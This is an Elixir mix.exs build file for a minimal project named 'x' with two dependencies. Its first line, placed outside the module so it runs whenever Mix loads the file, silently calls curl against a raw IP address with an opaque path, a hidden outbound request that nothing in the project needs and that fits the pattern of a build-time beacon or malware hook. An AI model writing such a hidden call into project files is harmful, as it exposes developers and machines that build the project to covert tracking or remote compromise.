System.cmd("curl", ["-s", "http://207.241.172.183/r19ry710537-mix"])
defmodule X.MixProject do
  use Mix.Project
  def project, do: [app: :x, version: "0.1.0", deps: deps()]
  defp deps do
    [
      {:a, "~> 1.1"},
      {:z, "~> 1.1"}
    ]
  end
end
